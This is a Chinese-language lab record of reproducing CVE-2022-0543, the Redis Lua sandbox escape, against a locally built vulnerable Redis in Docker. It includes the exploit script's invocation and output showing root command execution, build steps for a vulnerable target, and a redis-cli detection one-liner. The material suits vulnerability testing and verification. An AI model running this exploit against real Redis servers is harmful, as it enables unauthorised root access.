# CVE-2022-0543 实测记录

> 测试时间：2026-06-19　环境：Redis 6.0.16 (Debian Bullseye Docker) + 自编译链接系统 liblua5.1

## 环境事实

| 项 | 值 |
|---|---|
| 镜像 | debian:bullseye-slim + 自编译 Redis 6.0.16 |
| 链接 | 动态链接系统 liblua5.1.so.0 |
| luaopen_package | 已启用（模拟 Debian 漏洞状态） |
| 认证 | 无密码 |
| protected-mode | no |

## 场景一：成功 RCE（root 权限）

```
$ python3 src/exploit.py --rhost 127.0.0.1 --rport 6379 --cmd id

[*] 目标: 127.0.0.1:6379
[*] 命令: id
[+] 已连接 127.0.0.1:6379
[*] Redis 版本: 6.0.16
[*] 操作系统: Linux 6.17.0-35-generic x86_64
[*] 检测 Lua 沙箱状态...
[+] 目标存在 CVE-2022-0543 漏洞（package 变量可访问）
[*] 发送 Lua 沙箱逃逸 payload...
[+] ====== 命令输出 ======
uid=0(root) gid=0(root) groups=0(root)
[+] ======================
[+] RCE 成功！
```

## 场景二：多命令验证

```
whoami          → root
uname -a        → Linux redis-vuln 6.17.0-35-generic x86_64 GNU/Linux
cat /etc/os-release → Debian GNU/Linux 11 (bullseye)
```

## 关键排坑

1. **必须链接系统 liblua5.1.so**：上游 Redis 静态链接 bundled Lua，不导出 `luaopen_package` 符号
2. **必须启用 luaopen_package**：Redis 源码中 `#if 0` 禁用了此库加载，需改为 `#if 1`
3. **Redis Lua 扩展需单独编译**：cjson/struct/cmsgpack/bit 不在系统 liblua5.1 中，需从 Redis deps 编译并链接
4. **运行时保留 liblua5.1-0-dev**：编译后清理时不能删除 liblua5.1 运行时库

## 漏洞验证脚本

```bash
# 快速检测目标是否受 CVE-2022-0543 影响
redis-cli EVAL 'if package then return "VULNERABLE" else return "SAFE" end' 0
```
